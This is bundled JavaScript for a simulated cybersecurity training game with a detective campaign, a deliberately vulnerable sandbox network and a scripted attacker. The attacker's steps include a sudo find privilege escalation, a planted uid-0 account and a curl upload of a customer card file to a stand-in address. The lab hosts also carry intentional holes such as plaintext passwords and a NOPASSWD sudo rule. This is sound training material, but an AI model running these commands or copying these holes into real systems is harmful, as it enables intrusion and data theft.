        { do: "Shut Jonas's account as a way into web01. Blocking one address will not be enough.", hint: "ssh ops@web01, then: sudo usermod -L deploy", check: (p) => !!deployShut(p.w.hosts.web01, c3), say: "Good. That one stays shut, whatever address they use." },
        watch && { do: "Remove the script you left running on web01.", hint: `ssh ops@web01, then: sudo rm ${IMPLANT}`, check: (p) => implantGone(p.w.hosts.web01), say: "It told us what it knew. Good riddance." },
        key && { do: "Stop the stolen key from opening Mira's account on files01.", hint: `ssh ops@files01, then: sudo sed -i '/KEY-mira-sync/d' /home/mira/.ssh/authorized_keys`, check: (p) => keyShut(p.w.hosts.files01), say: "files01 no longer knows that key." },
        { do: "Keep the shop open and hold until they give up.", hint: "Watch the alerts. If they get in, find the session with: ps aux, then: sudo kill PID", check: (p) => !!p.w.data.night?.over }
      ].filter(Boolean);
      return {
        id: "camp-6",
        title: "02:17",
        level: 4,
        time: 8,
        practice: ["def-harden"],
        live: true,
        siem: true,
        place: "Operations room, the ninth night",
        intro: ["It is nearly time.", watch ? "Their script is still on web01, where you left it." : "They know you pulled their script. They will be early.", key ? "The stolen key still opens files01." : "The stolen key is dead. That is one door you do not have to hold.", "Shut what is open. Do not switch off the shop. It is the busiest week of their year.", "If you lose something, we go on. This does not end tonight either way."],
        brief: `The intruder returns when the clock runs out. Your account on every machine is **ops**, and your key is already in place: \`ssh ops@web01\`, \`ssh ops@files01\`.

Close each way in before they use it. The shop on web01 has to stay open for customers, so cutting that machine off is not an answer.`,
        goal: `Hold **web01** and **files01** until the intruder gives up. Your account is **ops** on both. The shop has to stay open.`,
        must: [steps2.length - 1],
        steps: steps2,
        build(w) {
          const net = buildNetwork(w, c3, { seat: "analyst" });
          net.live();
          return { entry: { host: "soc", user: "analyst" }, net };
        },
        finds: [],
        outro: (cc) => cc.night.lost.length ? ["They got through. Look at it, and remember what it looked like.", cc.night.lost.includes("files") ? "Eight nights of orders are gone. We cannot take that back." : "The ninth night is gone. We cannot take that back.", "We can still take the name."] : cc.night.shopDown ? ["Nothing left the building. Nothing got in either, for a while. The shop was dark too long.", "They hung up. And when they did, they went quiet on .77 as well."] : ["Nothing left the building.", "They hung up. And when they did, they went quiet on .77 as well.", "So let us go and see who lives there."]
      };
    },
    (c3) => ({
      id: "camp-7",
      title: "The machine nobody switched off",
      level: 4,
      time: 15,
      practice: ["creds-1"],
      place: `old01, ${OLD}`,
      intro: ["old01. It should have been switched off six weeks ago.", "It dropped every packet you sent on the first day. But the stolen logins went from there to files01, so those two talk.", "It belongs to Tayri Gear, so it is in scope. Go through files01, and knock from the inside."],
      brief: `**old01** (\`${OLD}\`) only accepts connections from files01, so you go through files01. Your own key now works there: \`ssh ops@files01\`.

You know whose machine this was, and you have already cracked one of the intruder's passwords. Back home, the archive you took is still locked. The note on files01 said how: the shop password, a dash, and the hour as 4 digits.`,
      goal: `Get into **old01** (\`${OLD}\`), which only listens to files01. Your account on files01 is **ops**. Find out who uses it, then open \`~/case/orders-n8.enc\` on your own machine. The note on files01 said how it is locked.`,
      must: [2, 4],
      build(w) {
        const net = buildNetwork(w, c3, { ops: true, scars: true });
        keep(net, "case/orders-n8.enc", c3.facts.archives[8]);
        net.live();
        return { entry: { host: "tayri", user: "learner" }, net };
      },
      steps: [
        { do: "Log in to files01 with your own key, as ops.", hint: "ssh ops@files01", check: (p) => p.cmds.some((x) => x.now?.host === "files01") },
        { do: "From files01, log in to old01. The ticket named the account. You already have the password.", hint: `ssh ecrane@${OLD}, with the password you cracked for the support account in the shop`, check: (p) => p.cmds.some((x) => x.now?.host === "old01"), say: "The password you cracked on the second day. Same hands, both doors." },
        { do: "Find the hidden folder in the home directory and read the log.", hint: "ls -la, then: cat ~/.hush/log.txt", check: (p) => p.out(/support on the shop is me/), say: "Jonas was careless. Mira was useful. That is all they were." },
        { do: "Read the draft next to it.", hint: "cat ~/.hush/draft.txt", check: (p) => p.out(/To: the buyer/), say: "He was right about the machine. He was right three times. It does not make this his to sell." },
        { do: "Go home and unlock the archive you copied from files01. Its password is the shop one, a dash, and the hour.", hint: `exit twice, then: openssl enc -d -aes-256-cbc -pbkdf2 -a -in ~/case/orders-n8.enc -pass pass:THEPASSWORD-${HOUR}`, check: (p) => p.out(/# pulled night \d/, /openssl/) }
      ],
      finds: [
        { id: "reuse", check: (p) => p.cmds.some((x) => x.now?.host === "old01") },
        { id: "draft", check: (p) => p.out(/To: the buyer/) }
      ],
      outro: ["Real names. Real cards. That is what was in the box.", "You have everything you need. Do not hand it over with the doors still open."]
    }),
    (c3) => {
      const n = c3.night || { lost: [], closed: {} }, d = n.closed;
      const steps2 = [
        (!d.deploy || d.deploy === "firewall") && { do: "web01: the deploy password is still known to the intruder. Lock the account.", hint: "ssh ops@web01, then: sudo usermod -L deploy", check: (p) => {
          const k = deployShut(p.w.hosts.web01, c3);
          return !!k && k !== "firewall" && k !== "sudo";
        } },
        d.deploy !== "sudo" && { do: "web01: deploy may still run find as root. Take that line out of /etc/sudoers.", hint: `ssh ops@web01, then: sudo sed -i '/usr.bin.find/d' /etc/sudoers`, check: (p) => !/^deploy .*find/m.test(p.w.hosts.web01.fs.read("/etc/sudoers")) },
        n.lost.includes("web") && { do: "web01: the intruder left an account with root power. Delete it.", hint: "cat /etc/passwd shows support with user number 0. Then: sudo userdel support", check: (p) => !p.w.hosts.web01.users.support },
        c3.choices.implant !== "pull" && !d.implant && { do: "web01: the script that runs at 02:17 is still there. Remove it.", hint: `sudo rm ${IMPLANT}`, check: (p) => implantGone(p.w.hosts.web01) },
        c3.choices.mira !== "lock" && !d.key && { do: "files01: the stolen key still opens Mira's account. Remove it.", hint: `ssh ops@files01, then: sudo sed -i '/KEY-mira-sync/d' /home/mira/.ssh/authorized_keys`, check: (p) => keyShut(p.w.hosts.files01) },
        { do: "files01: delete the stolen archives from the hidden folder. Your copy is the evidence.", hint: `ssh ops@files01, then: sudo rm -r ${STAGE}`, check: (p) => !p.w.hosts.files01.fs.walk(STAGE).some((x) => x.endsWith(".enc")) },
        { do: "old01: cut the forgotten machine off the network from your console.", hint: "exit back to your console, then: sudo isolate old01", check: (p) => !!p.w.hosts.old01.isolated, say: "Six weeks late." }
      ].filter(Boolean);
      return {
        id: "camp-8",
        title: "The name",
        level: 3,
        time: 12,
        practice: ["def-webfix"],
        siem: true,
        final: true,
        place: "Operations room, morning",
        intro: ["It is light outside. The client wants a name.", "First, the doors. Everything the intruder used, and everything you left open last night.", "Then you will tell me who it was, and show me how you know."],
        brief: "Clean up before you report. Your account on every machine is **ops**.\n\nClose what is still open after last night, on **web01**, **files01** and **old01**. When it is done, you name the intruder.",
        goal: "Close every way in that the intruder used on **web01** and **files01**, remove what was left behind, and cut **old01** off the network. Your account is **ops**.",
        must: steps2.map((_, i) => i),
        steps: steps2,
        build(w) {
          const net = buildNetwork(w, c3, { seat: "analyst", ops: true, scars: true });
          net.live();
          return { entry: { host: "soc", user: "analyst" }, net };
        },
        finds: [],
        outro: ["The doors are shut. Sit down.", "Four people could have done this. Give me one name, and three things that prove it."]
      };
    }
  ];
  var ENDINGS = {
    clean: { title: "Nothing left the building", lines: ["Elias Crane. Yes.", "Your proof stands on its own. They will pick him up before lunch.", "The orders are safe, the shop never closed, and a machine that should have been switched off six weeks ago is finally dark.", "He warned them three times and nobody wrote it down. Put that in the report too.", "You did this properly. I will not need to watch this network tonight."] },
    scarred: { title: "The right name, and a bill" }
  };
  function endingLines(c3, v) {
    if (v.ending === "clean") return ENDINGS.clean.lines;
    if (v.ending === "scarred") {
      const L2 = ["Elias Crane. Yes."], n = c3.night || { lost: [] };
      if (v.strong < 2) L2.push("But your proof is thin. A good lawyer walks him out by the evening. The name was right. The case was not.");
      if (n.lost.includes("files")) L2.push("Eight nights of orders reached the buyer. Tayri Gear is calling every customer today, one by one.");
      else if (n.lost.includes("web")) L2.push("The last night of orders reached the buyer. Tayri Gear is calling those customers today.");
      if (c3.wrong) L2.push("You gave me an innocent name first. The client heard it. That person will not forget it either.");
      if (n.shopDown) L2.push("And the shop was dark in the busiest week of the year. They will remember that part.");
      L2.push("He warned them three times and nobody wrote it down. Put that in the report too.", "It is over. It could have cost less. You know where.");
      return L2;
    }
    return [];
  }
  var wrongLines = {
    jonas: ["Jonas kept a bad password and told the wrong person about it. That is a mistake, not a crime.", "Whoever came at 02:17 was not in the building. Jonas was, every morning, at his own desk.", "Look again."],
    mira: ["It was Mira's account. It was never Mira.", "Her name came from one machine, and she sits at another. You saw both addresses.", "Someone wanted you to say that name. Look again."],
    nora: ["Nora opened the ticket that would have prevented all of this.", "You have nothing on Nora. You know that. Look again."]
  };

  // src/ui/campaign.js
  var NUM = ["One", "Two", "Three", "Four", "Five", "Six", "Seven", "Eight"];
  var Campaign = class {
    constructor(api) {
      this.api = api;
      this.c = loadCase();
    }
    chapter(i) {
      const ch = CHAPTERS[i](this.c);
      return Object.assign(ch, { track: "Campaign", number: i + 1 });
    }
    save() {
      saveCase(this.c);
      window.dispatchEvent(new CustomEvent("bp-case"));
    }
    open() {
      const { wm: wm2 } = this.api;
      if (this.win && wm2.wss.some((s2) => s2.includes(this.win))) wm2.close(this.win);
      const free = wm2.wss.findIndex((x) => !x.length), ws = wm2.wss[wm2.cur].length && free >= 0 ? free : wm2.cur;
      this.win = wm2.open(CampaignApp(this), { ws, tag: "story" });
      wm2.goWs(ws);
    }
    async ensure() {
      if (!this.c) {
        this.c = await newCase();
        this.save();
      }
    }
    async begin() {
      await this.ensure();
      return this.play(this.c.chapter);
    }
    async replay(i) {
      if (!rewind(this.c, i)) return;
      this.save();
      return this.play(i);
    }
    restart() {
      dropCase();
      this.c = null;
      window.dispatchEvent(new CustomEvent("bp-case"));
    }
    async play(i) {
      if (this.busy || this.api.wm.gate) return;
      this.busy = true;
      try {
        const c3 = this.c;
        if (i >= CHAPTERS.length) return await this.name();
        mark(c3, i);
        this.save();
        const ch = this.chapter(i);
        await scene({ kicker: `Chapter ${NUM[i].toLowerCase()}`, title: ch.title, lines: ch.intro, next: ch.live ? "Start the clock" : "Begin" });
        this.api.startMission(ch, { onStart: (s2, r) => this.wire(ch, s2, r), onWin: (level) => this.finish(i, ch, level) });
      } finally {
        this.busy = false;
      }
    }
    /* radio lines, evidence and the ninth night, all driven by the running lab */
    wire(ch, s2, r) {
      const c3 = this.c, { wm: wm2 } = this.api, radio = new Radio(wm2.desk, (t2) => s2.onSay?.(t2)), said = /* @__PURE__ */ new Set(), found = new Set(c3.evidence);
      this.run = { s: s2, r, radio, found };
      const look = () => {
        if (s2._won && !ch.live) return;
        ch.steps.forEach((st, k) => {
          if (st.say && !said.has(k) && s2.stepDone(k)) {
            said.add(k);
            radio.say(st.say);
          }
        });
        ch.finds.forEach((f2) => {
          let ok2 = false;
          try {
            ok2 = f2.check(s2.progress);
          } catch {
          }
          if (ok2 && !found.has(f2.id)) {
            found.add(f2.id);
            wm2.toast(`<b>Evidence:</b> ${EVIDENCE[f2.id].name}`, "good");
          }
        });
      };
      const off = s2.w.on(look), dispose = s2.dispose.bind(s2);
      s2.dispose = () => {
        off();
        radio.stop();
        dispose();
      };
      if (!ch.live) return;
      const time = h("b", {}), tray = h("div", { class: "tray live" }, h("span", { class: "dot" }), time);
      const pause = h("button", { class: "tray", onclick: () => {
        s2.w.paused = !s2.w.paused;
        pause.textContent = s2.w.paused ? "Resume" : "Pause";
      } }, "Pause");
      const night = new NinthNight(s2.w, r.net, c3, {
        level: s2.level,
        say: (t2, kind) => radio.say(t2, kind),
        onTick: (left) => {
          time.textContent = left > 0 ? `02:17 in ${Math.floor(left / 60)}:${String(left % 60).padStart(2, "0")}` : "THEY ARE HERE";
        },
        onEnd: (res) => {
          c3.night = res;
          wm2.setTray([]);
          setTimeout(() => {
            if (!s2.w.dead) s2.win();
          }, 1500);
        }
      });
      s2.w.data.night = night;
      night.onTick(night.left);
      wm2.setTray([tray, pause]);
      night.start();
    }
    async finish(i, ch, level) {
      const c3 = this.c, { s: s2, r, radio, found } = this.run, { wm: wm2, clearAll: clearAll2 } = this.api;
      if (this.busy) return;
      this.busy = true;
      try {
        await radio.drain();
        if (s2.w.dead) return;
        const say2 = (o) => scene({ kicker: `Chapter ${NUM[i].toLowerCase()}`, title: ch.title, ...o });
        await say2({ lines: typeof ch.outro === "function" ? ch.outro(c3) : ch.outro, next: "Continue" });
        if (ch.live && c3.night.lost.length) {
          const pick2 = await ask({ kicker: "The ninth night", title: "They got something. Do you live with it?", options: [
            { id: "on", label: "Carry on", text: "The loss stays in the story, and in the ending." },
            { id: "again", label: "Play the night again", text: "Back to the operations room, with the clock reset." }
          ] });
          if (pick2 === "again") {
            clearAll2();
            rewind(c3, i);
            this.save();
            this.busy = false;
            return this.play(i);
          }
        }
        c3.evidence = [...found];
        if (ch.choice) {
          const id = await ask({ kicker: "Your call", title: ch.choice.ask, options: ch.choice.options });
          c3.choices[ch.choice.id] = id;
          await scene({ lines: [ch.choice.options.find((o) => o.id === id).reply], next: "Continue" });
        }
        if (!ch.live) packHome(c3, r.net.me, r.net.me.users[r.entry.user].home);
        ch.after?.(c3);
        c3.done.push(i);
        c3.levels[i] = level;
        c3.chapter = i + 1;
        this.save();
        clearAll2();
        if (ch.final) return await this.name();
        this.open();
        wm2.toast(`Chapter ${i + 1} done. The next one is ready.`, "good");
      } finally {
        this.busy = false;
      }
    }
    async name() {
      const c3 = this.c;
      for (; ; ) {
        const { who, picks } = await accuse({ suspects: SUSPECTS, evidence: c3.evidence.map((id) => ({ id, ...EVIDENCE[id] })) }), v = verdict(c3, who, picks);
        if (v.ending === "wrong") {
          c3.wrong = (c3.wrong || 0) + 1;
          this.save();
          await scene({ title: "No.", lines: wrongLines[who], next: "Look again" });
          continue;
        }
        c3.ending = v.ending;
        this.save();
        await scene({ kicker: TITLE, title: ENDINGS[v.ending].title, lines: endingLines(c3, v), next: "Close the case" });
        window.dispatchEvent(new CustomEvent("bp-campaign-end", { detail: { ending: v.ending } }));
        return this.open();
      }
    }
  };
  function CampaignApp(camp) {
    const node = h("div", { class: "camp" });
    const draw = () => {
      const c3 = camp.c, at = c3?.chapter ?? 0, over = !!c3?.ending;
      node.innerHTML = "";
      const main2 = h("button", { class: "st-go", onclick: () => camp.begin() }, !c3 ? "Start the story" : at >= CHAPTERS.length ? "Name the intruder" : at === 0 && !c3.done.length ? "Start chapter one" : `Continue with chapter ${NUM[at].toLowerCase()}`);
      node.append(h("div", { class: "camp-hero" }, h("img", { src: "brand.png", alt: "" }), h(
        "div",
        {},
        h("h1", {}, TITLE),
        h("p", {}, over ? `Case closed: ${ENDINGS[c3.ending].title.toLowerCase()}. Replay a chapter below to decide differently.` : "A story inside TAyriBox. Someone comes to the same company every night at 02:17. Tonight would be the ninth time. Eight chapters, one case, and what you do in one stays done in the next."),
        h("div", { class: "st-act" }, !over && main2, DifficultyPicker())
      )));
      const facts = c3 || { facts: { archives: {} }, choices: {}, evidence: [], start: Date.now(), done: [] };
      const list2 = h("ol", { class: "camp-list" }, ...CHAPTERS.map((mk, i) => {
        const ch = mk(facts), done = i < at, now = !over && i === at, seen = done || now;
        const pract = now && ch.practice.map(byId2).filter(Boolean);
        return h(
          "li",
          { class: done ? "done" : now ? "now" : "next" },
          h("span", { class: "no" }, done ? h("span", { class: "ic", html: ICON.check }) : String(i + 1)),
          h(
            "div",
            {},
            h("b", {}, seen ? ch.title : "Not yet"),
            seen && h("span", {}, ch.place + (done && c3.levels[i] ? ` \xB7 ${levelName(c3.levels[i])}` : ` \xB7 about ${ch.time} min`)),
            pract?.length ? h("span", { class: "prac" }, "Practice first: ", ...pract.map((m2) => h("button", { onclick: () => camp.api.startMission(m2) }, m2.title))) : null
          ),
          done && c3.marks?.[i] && h("button", { class: "redo", title: "Go back to this chapter. Everything after it is undone.", onclick: async () => {
            if (await ask({ kicker: `Chapter ${NUM[i].toLowerCase()}`, title: "Go back to this chapter?", options: [{ id: "yes", label: "Go back", text: "Everything you did after this point is undone." }, { id: "no", label: "Stay", text: "Keep the story as it is." }] }) === "yes") camp.replay(i);
          } }, "Replay")
        );
      }));
      const file2 = h("div", { class: "camp-file" }, h("h3", {}, "Case file"));
      if (!c3?.evidence.length) file2.append(h("p", { class: "muted" }, "Empty. What you find in each chapter is kept here, and you will need it at the end."));
      else file2.append(h("ul", {}, ...c3.evidence.map((id) => h("li", {}, h("b", {}, EVIDENCE[id].name), h("span", {}, EVIDENCE[id].text)))));
      const made = CHAPTERS.map((mk) => mk(facts).choice).filter((q) => q && c3?.choices[q.id]);
      if (made.length || c3?.night) file2.append(h("h3", {}, "What you decided"), h(
        "ul",
        {},
        ...made.map((q) => h("li", {}, h("b", {}, q.options.find((o) => o.id === c3.choices[q.id]).label), h("span", {}, q.ask))),
        c3.night && h("li", {}, h("b", {}, c3.night.lost.length ? "The ninth night was lost" : "The ninth night was held"), h("span", {}, c3.night.lost.includes("files") ? "The archives reached the buyer." : c3.night.lost.length ? "One night of orders reached the buyer." : c3.night.shopDown ? "Nothing left, but the shop went dark." : "Nothing left the building."))
      ));
      if (c3) {
        const again = h("button", { class: "st-skip", onclick: async () => {
          if (await ask({ title: "Start the story over?", options: [{ id: "yes", label: "Start over", text: "The case file is deleted. New passwords, same intruder." }, { id: "no", label: "Keep playing", text: "Nothing changes." }] }) === "yes") camp.restart();
        } }, "Start over");
        file2.append(again);
      }
      node.append(h("div", { class: "camp-body" }, list2, file2));
    };
    window.addEventListener("bp-case", draw);
    draw();
    return { icon: ICON.play, title: "Campaign", sub: TITLE, node, dispose: () => window.removeEventListener("bp-case", draw) };
  }

  // src/missions/sandbox.js
  function buildSandbox() {
    const w = newWorld({ speed: 1 });
    const you = attacker(w);
    const flags = {};
    const F = (k) => flags[k] = mkFlag();
    const shop = shopHost(w, {
      name: "web01",
      ips: ["10.10.10.20"],
      dns: ["shop.tayri.lab"],
      users: { deploy: { pass: "dragon2025", groups: ["sudo"], gecos: "Deploy" } },
      sudoers: ["deploy ALL=(ALL) NOPASSWD: /usr/bin/find"],
      site: { users: [{ name: "admin", pass: "autumn2025", role: "admin" }, { name: "nora", pass: "sunshine1", role: "customer" }], secret: `web admin area: ${F("web-admin")}`, backup: `internal: the deploy ssh password is dragon2025
${F("web-backup")}
`, invoiceFlag: F("web-invoice") },
      conf: {},
      files: { "/home/deploy/user.txt": { c: `${F("web-user")}
`, owner: "deploy" }, "/root/root.txt": { c: `${F("web-root")}
`, owner: "root", mode: 384 } }
    });
    const files = w.addHost({
      name: "files01",
      ips: ["10.10.10.30"],
      dns: ["files.tayri.lab"],
      role: "File server",
      users: { mira: { pass: pick(["password1", "qwerty123", "welcome2025"]), groups: ["sudo"] } },
      services: [{ name: "ssh" }],
      sudoers: ["mira ALL=(ALL) NOPASSWD: ALL"],
      files: { "/srv/share/passwords.old": { c: `old accounts
admin:autumn2025
backup-svc:${pick(["monkey123", "letmein2024"])}
`, mode: 420, owner: "mira" }, "/home/mira/notes.txt": { c: `${F("files-user")}
TODO: stop leaving passwords.old world-readable in /srv/share
`, owner: "mira" }, "/root/root.txt": { c: `${F("files-root")}
`, owner: "root", mode: 384 } }
    });
    const db2 = w.addHost({
      name: "db01",
      ips: ["10.10.10.40"],
      role: "Database",
      services: [{ name: "ssh" }, { name: "mysql", port: 3306, product: "MySQL", version: "8.0.35", bind: "0.0.0.0" }],
      users: { dba: { pass: strong() } },
      files: { "/root/flag.txt": { c: `${F("db-root")}
`, owner: "root", mode: 384 } }
    });
    w.zone = { "tayri.lab": [["NS", "ns1.tayri.lab"], ["MX", "mail.tayri.lab"], ["TXT", "tayri-verify=do-not-scan-outside-lab"]], "shop.tayri.lab": [["A", "10.10.10.20"]], "files.tayri.lab": [["A", "10.10.10.30"]], "secret.tayri.lab": [["A", "10.10.10.40"]] };
    w.axfr = true;
    w.whois = { "tayri.lab": "Domain: tayri.lab\nRegistrant: Tayri Gear (simulated)\nName Server: ns1.tayri.lab\nNote: this is a self-contained training domain" };
    detectors(w);
    customers(w);
    const allFlags = Object.values(flags);
    w.scoreTargets = [
      { host: "web01", name: "Web: admin area (SQL injection)", flag: flags["web-admin"] },
      { host: "web01", name: "Web: hidden backup", flag: flags["web-backup"] },
      { host: "web01", name: "Web: invoice leak (IDOR)", flag: flags["web-invoice"] },
      { host: "web01", name: "Web: deploy user shell", flag: flags["web-user"] },
      { host: "web01", name: "Web: root on web01", flag: flags["web-root"] },
      { host: "files01", name: "Files: mira login", flag: flags["files-user"] },
      { host: "files01", name: "Files: root on files01", flag: flags["files-root"] },
      { host: "db01", name: "DB: root on db01", flag: flags["db-root"] }
    ];
    return { w, entry: { host: "tayri", user: "learner" }, flags: allFlags, targets: w.scoreTargets };
  }

  // src/missions/live.js
  function buildLive({ speed = 1 } = {}) {
    const w = newWorld({ speed });
    const con = soc(w);
    const web3 = shopHost(w, {
      name: "web01",
      ips: ["10.10.10.20", "10.10.20.20"],
      dns: ["shop.tayri.lab"],
      users: { ...opsUser, deploy: { pass: "dragon2025", groups: ["sudo"], gecos: "Deploy" } },
      sudoers: [...opsSudo, "deploy ALL=(ALL) NOPASSWD: /usr/bin/find"],
      site: { users: [{ name: "admin", pass: "autumn2025", role: "admin" }], secret: "admin" },
      conf: {},
      files: { "/srv/customers.csv": { c: "name,email,card\nnora,nora@mail.lab,4410\nsam,sam@mail.lab,9034\n", owner: "root", mode: 416 } }
    });
    detectors(w);
    customers(w);
    void con;
    return { w, web: web3, entry: { host: "soc", user: "analyst" } };
  }
  var STAGES = [
    { key: "recon", say: "An outside host is scanning the network.", weight: 0 },
    { key: "brute", say: 'They are guessing SSH passwords for "deploy".', weight: 1 },
    { key: "login", say: "They guessed the password and logged in as deploy.", weight: 2 },
    { key: "privesc", say: "They used a sudo mistake to become root.", weight: 3 },
    { key: "persist", say: 'They created a hidden account called "support".', weight: 3 },
    { key: "exfil", say: "They are copying the customer card file off the host.", weight: 4 }
  ];
  var RedTeam = class {
    constructor(w, web3, { onNarrate, onEnd, pace = 1 } = {}) {
      this.w = w;
      this.web = web3;
      this.ip = "203.0.113.66";
      this.stage = 0;
      this.onNarrate = onNarrate || (() => {
      });
      this.onEnd = onEnd || (() => {
      });
      this.pace = pace;
      this.alive = true;
      this.ipChanges = 0;
      this.objective = false;
      this.rooted = false;
      this.narrated = {};
      this.stall = 0;
    }
    blockedAtNetwork() {
      return this.web.fw.bans.has(this.ip) || this.web.fw.on && this.web.fw.rules.some((r) => r.from.includes(this.ip) && (r.act === "deny" || r.act === "reject"));
    }
    sshGuessable() {
      return this.web.sshConf?.passwordauthentication !== "no" && !!this.web.users.deploy && !this.web.users.deploy.locked;
    }
    start() {
      this.loop();
      this.onNarrate({ sev: "info", text: "Red team engaged. Watch the alerts and log search. Stop them before they reach the customer data." });
    }
    stop() {
      this.alive = false;
    }
    narrate(s2, text) {
      if (this.narrated[s2]) return;
      this.narrated[s2] = 1;
      this.onNarrate({ sev: STAGES.find((x) => x.key === s2)?.weight >= 3 ? "high" : "med", text });
    }
    async loop() {
      const step = () => 2600 / this.pace + rand(0, 900);
      try {
        while (this.alive && !this.objective) {
          await this.w.sleep(step());
          if (!this.alive) return;
          if (this.w.paused) continue;
          await this.tick();
        }
      } catch (e) {
        if (e?.name !== "AbortError") console.error(e);
      }
    }
    async tick() {
      const web3 = this.web, w = this.w;
      if (web3.isolated) {
        if (this.rooted) {
          this.narrate("iso", "The attacker lost their connection \u2014 the host is isolated.");
        }
      }
      if (this.blockedAtNetwork() && !this.rooted) {
        if (this.ipChanges < 2) {
          this.ipChanges++;
          this.ip = `203.0.113.${rand(70, 240)}`;
          this.onNarrate({ sev: "med", text: `Blocked. The attacker moved to a new address (${this.ip}) and is trying again.` });
          this.stage = Math.min(this.stage, 1);
          return;
        }
        this.alive = false;
        return this.onEnd({ win: true, reason: "The attacker was blocked at the firewall and gave up. The network held." });
      }
      const s2 = STAGES[Math.min(this.stage, STAGES.length - 1)];
      switch (s2.key) {
        case "recon": {
          w.log(web3, "fw", `kernel: [UFW AUDIT] IN=eth0 SRC=${this.ip} DST=10.10.10.20 PROTO=TCP SYN probes=1000`, { ip: this.ip, type: "scan", sev: "low" });
          this.narrate("recon", s2.say);
          this.stage++;
          break;
        }
        case "brute": {
          for (let i = 0; i < 6; i++) web3.sshAuth("deploy", { pass: "x" + i }, this.ip);
          this.narrate("brute", s2.say);
          if (!this.sshGuessable() || this.blockedAtNetwork()) {
            if (++this.stall > 5) {
              this.alive = false;
              return this.onEnd({ win: true, reason: this.sshGuessable() ? "The attacker could not get past the firewall and gave up." : "Password login is off, so the password guessing was useless. The attacker gave up." });
            }
            return;
          }
          this.stall = 0;
          this.stage++;
          break;
        }
        case "login": {
          if (!this.sshGuessable() || this.blockedAtNetwork()) {
            if (++this.stall > 5) {
              this.alive = false;
              return this.onEnd({ win: true, reason: "The attacker lost their way in and gave up." });
            }
            this.stage = 1;
            return;
          }
          const a = web3.sshAuth("deploy", { pass: "dragon2025" }, this.ip);
          if (!a.ok) {
            this.stage = 1;
            return;
          }
          this.sessionPid = a.pid;
          this.rooted = false;
          this.narrate("login", s2.say);
          this.stage++;
          break;
        }
        case "privesc": {
          if (!web3.procs.some((p) => p.pid === this.sessionPid) || web3.isolated) {
            this.narrate("lost", "The attacker session was cut.");
            return this.lost();
          }
          await w.run(web3, "deploy", "sudo find /tmp -maxdepth 0 -exec whoami \\;");
          w.log(web3, "proc", `audit: uid change 1000 -> 0 exe=/bin/bash`, { type: "privesc", sev: "high", user: "deploy", ip: this.ip });
          w.emit("priv", { host: web3.name, user: "root" });
          this.rooted = true;
          this.narrate("privesc", s2.say);
          this.stage++;
          break;
        }
        case "persist": {
          if (web3.isolated) return this.lost();
          web3.addUser("support", { uid: 0 });
          w.log(web3, "auth", `useradd[${rand(4e3, 4999)}]: new user: name=support, uid=0`, { ip: this.ip, user: "support", type: "useradd", sev: "high" });
          w.emit("user", { host: web3.name, user: "support" });
          this.narrate("persist", s2.say);
          this.stage++;
          break;
        }
        case "exfil": {
          if (web3.isolated) return this.lost();
          w.log(web3, "proc", `audit: EXECVE uid=0 a0="curl" a1="-T" a2="/srv/customers.csv" dest=${this.ip}:443`, { type: "exfil", sev: "crit", user: "root", ip: this.ip });
          w.emit("exfil", { host: web3.name, file: "/srv/customers.csv" });
          this.objective = true;
          this.alive = false;
          return this.onEnd({ win: false, reason: "The attacker copied the customer card file off the host. Objective reached \u2014 they win this round." });
        }
      }
    }
    lost() {
      if (this.rooted && !this.web.procs.some((p) => p.pid === this.sessionPid)) {
        this.stage = Math.max(this.stage, 2);
        this.rooted = false;
      }
    }
  };

  // src/ui/tour.js
  var KEY4 = "bp-tour";
  var tourSeen = () => !!localStorage.getItem(KEY4);
  var kbd = (...k) => k.map((x) => `<kbd>${x}</kbd>`).join(" + ");
  var code = (c3) => `<code>${c3}</code>`;
  var list = (a) => a.length < 2 ? a.join("") : `${a.slice(0, -1).join(", ")} and ${a.at(-1)}`;
  var active = null;
  async function startTour(api) {
    if (active) return;
    active = {};
    api.wm.gate = () => false;
    const how = await briefing({
      kicker: "Guardian of TAyriBox",
      go: "Begin training",
      skip: "Skip the tour",
      lines: [
        "You found your way in. Good.",
        "I am the Arch Knight. I guard TAyriBox, the network behind this screen.",
        "Every machine in it is simulated. Attack them, break them, defend them. Nothing you do here reaches a real computer.",
        "Give me three minutes and I will show you how to use this place."
      ]
    });
    if (how === "skip") {
      active = null;
      return finish(api, false);
    }
    active = new Tour(api);
  }
  function finish(api, all) {
    localStorage.setItem(KEY4, all ? "done" : "skipped");
    api.wm.gate = null;
    active = null;
    if (!all && api.session()?.kind !== "mission") api.home();
    api.wm.toast(all ? "<b>Tour complete.</b> Replay it any time: launcher, then Guided tour." : "Tour skipped. You can start it from the launcher: <b>Guided tour</b>.", all ? "good" : "");
  }
  function steps(api) {
    const { wm: wm2 } = api;
    const S = () => api.session();
    const winOf = (title) => wm2.wss[wm2.cur].find((w) => w.app.title === title)?.el;
    const term = () => S()?.terms[0];
    const type = async (line) => {
      const t2 = term();
      if (!t2 || t2.busy) return;
      t2.input.value = "";
      for (const ch of line) {
        t2.input.value += ch;
        await new Promise((r) => setTimeout(r, 45));
      }
      await new Promise((r) => setTimeout(r, 220));
      t2.input.value = "";
      t2.submit(line);
    };
    const lab = { ready: () => S()?.kind === "sandbox" && !!term(), before: () => {
      if (S()?.kind !== "sandbox" || !term()) api.lab();
    } };
    const picker = { ready: () => wm2.cur === 0 && !!winOf("Missions"), before: () => {
      wm2.hideLauncher();
      wm2.goWs(0);
      if (!winOf("Missions")) api.missions();
      const map = wm2.wss[0].find((w) => w.app.title === "Network Map");
      if (map) wm2.close(map);
    } };
    const card2 = () => el('.browser .card[data-id="term-1"]') || el(".browser .card");
    const inMission = { ready: () => S()?.mission?.id === "term-1", before: () => {
      if (S()?.mission?.id !== "term-1") api.mission("term-1");
    } };
    let ran;
    const watch = () => {
      if (ran?.w !== S()?.w) ran = S() && new Progress(S().w);
      return ran;
    };
    watch();
    return [
      {
        ...lab,
        target: () => winOf("Terminal"),
        say: "This is your terminal. Every tool you will use runs from here. Start small: ask the machine who you are.",
        task: `Type ${code("whoami")} and press ${kbd("Enter")}`,
        done: () => watch()?.ran(/^\s*whoami\b/),
        show: () => type("whoami"),
        typing: true
      },
      {
        ...lab,
        target: () => winOf("Terminal"),
        say: "That is your account on this machine. Now find out who else is here. A ping sweep knocks on every address and lists the ones that answer.",
        task: `Run ${code("nmap -sn 10.10.10.0/24")}`,
        done: () => watch()?.okRan(/nmap\s+.*10\.10\.10\.0\/24/),
        show: () => type("nmap -sn 10.10.10.0/24"),
        typing: true
      },
      { ...lab, target: () => winOf("Network Map"), say: "The Network Map draws the same machines. You are at the bottom, the servers are above you. In a live attack, a server that falls turns red." },
      {
